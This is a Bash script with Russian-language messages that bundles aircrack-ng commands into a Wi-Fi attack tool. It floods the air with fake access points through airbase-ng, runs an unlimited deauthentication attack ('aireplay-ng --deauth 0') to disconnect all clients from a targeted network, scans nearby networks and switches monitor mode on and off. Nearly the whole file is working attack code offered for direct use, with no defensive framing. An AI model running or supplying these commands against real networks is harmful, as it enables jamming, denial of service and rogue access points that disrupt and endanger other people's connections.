#!/bin/bash

spammer() {
    COUNT="$1"
    NAME="$2"
    IFACE="$3"

    echo "Запуск создания $COUNT фейковых сетей с именем $NAME на интерфейсе $IFACE"

    for i in $(seq 1 "$COUNT"); do
        RAND_MAC=$(printf '02:%02X:%02X:%02X:%02X:%02X' $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)))
        RAND_CH=$((RANDOM % 11 + 1))
        airbase-ng -a "$RAND_MAC" -e "$NAME-$i" -c "$RAND_CH" "$IFACE" >/dev/null 2>&1 &
    done
    wait
}

deauth() {
    BSSID="$1"
    IFACE="$2"
    CHANNEL="$3"

    echo "Отключение клиентов от Wi-Fi сети с BSSID: $BSSID на интерфейсе: $IFACE"

    iwconfig "$IFACE" channel "$CHANNEL"

    aireplay-ng --deauth 0 -a "$BSSID" "$IFACE"
}

scanner() {
    IFACE="$1"

    echo "Сканирование сетей на интерфейсе: $IFACE"

    airodump-ng "$IFACE"
}

monitor() {
    ACTION="$1"
    IFACE="$2"

    if [ "$ACTION" = "1" ]; then
        echo "Включение режима мониторинга на $IFACE"
        airmon-ng start "$IFACE"
    elif [ "$ACTION" = "2" ]; then
        echo "Выключение режима мониторинга на $IFACE"
        airmon-ng stop "$IFACE"
    else
        echo "Неверный выбор."
    fi
}

FUNC="$1"
shift
"$FUNC" "$@"